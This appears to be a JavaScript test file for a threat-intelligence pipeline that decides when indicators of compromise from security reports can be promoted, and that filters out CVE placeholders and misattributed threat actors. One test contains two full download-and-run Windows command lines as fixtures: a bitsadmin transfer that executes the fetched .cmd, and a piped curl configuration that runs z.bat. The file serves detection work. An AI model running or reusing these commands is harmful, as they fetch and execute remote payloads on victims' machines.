/**
 * Follow-ups of review batch 36313-36360: publisher "Block <value>" advice and
 * two more download-and-run shapes in the promote gate, CVE placeholders and
 * reporters / tools stored as threat actors.
 */
import test from 'node:test';
import assert from 'node:assert/strict';
import { classifyPromoteEligibility } from './promotion.js';
import { groundAiVulnerabilities, groundStoredVulnerabilities } from './vulnerabilityGrounding.js';
import { groundStoredPublisherEntities } from './publisherEntityGrounding.js';

const row = (candidate_type, normalized_value, text, extra = {}) => ({
  id: 1, candidate_type, normalized_value, original_value: normalized_value, review_status: 'pending',
  assessment: 'context_only', role: 'reference', match_state: 'context_only', is_ioc: true,
  evidence_text: 'The report mentions the value here.', has_original_document_occurrence: true,
  evidence: { membership_outcome: 'context_only', occurrences: [{ form: 'standalone', surrounding_text: text, source_relation: 'contextual' }] },
  ...extra
});
const code = (c, corroboration) => classifyPromoteEligibility(c, { corroboration }).code;
const NOTE = 'The publisher tells readers to block this exact value.';

test('"Block <value>" advice makes the exact value promotable with corroboration', () => {
  const ip = row('ip', '203.0.113.176', 'Block 203[.]0[.]113[.]176 and search egress logs from 07:00 UTC on December 22.');
  assert.notEqual(code(ip), 'promote_insufficient_evidence');
  const list = 'Block and hunt the infrastructure. Block failproxy.space, nailproxy.space, shaftgaft.click and 62.60.226[.]113. DNS blocking alone is bypassed.';
  for (const [t, v] of [['domain', 'failproxy.space'], ['domain', 'shaftgaft.click'], ['ip', '62.60.226.113']]) {
    assert.equal(code(row(t, v, list)), 'promote_corroboration_required', v);
    assert.equal(classifyPromoteEligibility(row(t, v, list), { corroboration: NOTE }).ok, true, v);
  }
});

test('a value that is not the object of the advice stays blocked', () => {
  const cases = [
    ['domain', 'cdn.vendor.net', 'Do not block cdn.vendor.net, legitimate clients use it.'],
    ['domain', 'cdn.vendor.net', 'Blocking cdn.vendor.net alone does not stop the download.'],
    ['domain', 'cdn.vendor.net', 'Block failproxy.space and update the agent from cdn.vendor.net.'],
    ['domain', 'failproxy.space', 'Block api.failproxy.space at the resolver.'],
    ['ip', '104.21.0.1', 'Block failproxy.space. Also alert on TLS connections to 104.21.0.1.'],
    ['domain', 'cdn.vendor.net', 'Block cdn.vendor.net only if you do not use the product.']
  ];
  for (const [t, v, text] of cases) assert.equal(code(row(t, v, text), NOTE), 'promote_insufficient_evidence', text);
  const provider = row('domain', 'files.provider.com', 'Block files.provider.com for users who do not need it.', { policy_decision: 'context_only_provider_service' });
  assert.equal(code(provider, NOTE), 'promote_outside_publisher_scope');
});

test('bitsadmin and piped curl configuration that run the downloaded file are operational', () => {
  const bits = String.raw`cmd /c start "" /min cmd /c bitsadmin /transfer j https://lure1611[.]com/ue/c/4AVJ "%TEMP%\4AVJ.cmd" ^>"%TEMP%\b.log" 2^>^&1 ^& "%TEMP%\4AVJ.cmd"`;
  assert.equal(code(row('url', 'https://lure1611.com/ue/c/4AVJ', bits)), 'promote_corroboration_required');
  const piped = String.raw`cmd /c "cd %APPDATA%\Themes&(echo.url https://box7258[.]com/ue/c/Vp8d)|%WINDIR%\System32\curl.exe -K- -m90 --proxy-anyauth -oz.bat&z.bat"`;
  assert.equal(code(row('url', 'https://box7258.com/ue/c/Vp8d', piped)), 'promote_corroboration_required');
  // Another file runs, nothing runs, or the URL is not defanged.
  assert.equal(code(row('url', 'https://box7258.com/ue/c/Vp8d', piped.replace('&z.bat"', '&other.bat"')), NOTE), 'promote_insufficient_evidence');
  assert.equal(code(row('url', 'https://lure1611.com/ue/c/4AVJ', bits.replace(/ \^& .*$/, '')), NOTE), 'promote_insufficient_evidence');
  assert.equal(code(row('url', 'https://lure1611.com/ue/c/4AVJ', bits.replace('[.]', '.')), NOTE), 'promote_insufficient_evidence');
});

const doc = (...texts) => ({ blocks: texts.map((text, i) => ({ id: `b${i}`, type: 'paragraph', text })) });

test('a CVE placeholder is not a vulnerability entity, a real CVE stays', () => {
  const document = doc('Exploitation of CVE-2026-1234 was seen. A tracking id CVE-2026-XXXXX is pending.');
  const { value } = groundAiVulnerabilities({
    entities: [{ name: 'CVE-2026-XXXXX' }, { name: 'CVE-2026-XXXXX (Power BI)' }, { name: 'CVE-YYYY-NNNN' }, { name: 'CVE-2026-1234' }, { name: 'XXXX Stealer' }],
    relationships: [{ subject_ref: 'XXXX Stealer', object_ref: 'CVE-2026-XXXXX' }]
  }, document);
  assert.deepEqual(value.entities.map((e) => e.name), ['CVE-2026-1234', 'XXXX Stealer']);
  assert.equal(value.relationships.length, 0);
  assert.deepEqual(groundStoredVulnerabilities({ entities: [{ entity_id: 9, name: 'CVE-2026-XXXXX' }] }, document).entity_ids_removed, [9]);
});

test('a reporter or a tool is not a threat actor; named actors stay', () => {
  const document = doc(
    'The campaign, initially reported by Field Effect, involved the updater for SerDia.',
    'Beyond ARTEX: What CyberStrikeAI teaches defenders about agentic offensive frameworks',
    'CyberStrikeAI allows threat actors to execute familiar intrusion techniques with speed.',
    'The intrusion was reported by Qilin on its leak site. Qilin claimed the attack.',
    'Storm-1234 deployed the loader.'
  );
  const actor = (entity_id, name, entity_type = 'threat_actor') => ({ entity_id, name, entity_type });
  const r = groundStoredPublisherEntities({
    summary: 'Field Effect reported it.',
    entities: [actor(1, 'Field Effect'), actor(2, 'CyberStrikeAI'), actor(3, 'Qilin'), actor(4, 'Storm-1234'), actor(5, 'Unnamed Crew'), actor(6, 'Field Effect', 'organization')]
  }, { report: { source_url: 'https://www.microsoft.com/x' }, document });
  assert.deepEqual(r.entity_ids_removed, [1, 2]);
  assert.equal(r.summary, 'Field Effect reported it.');
});
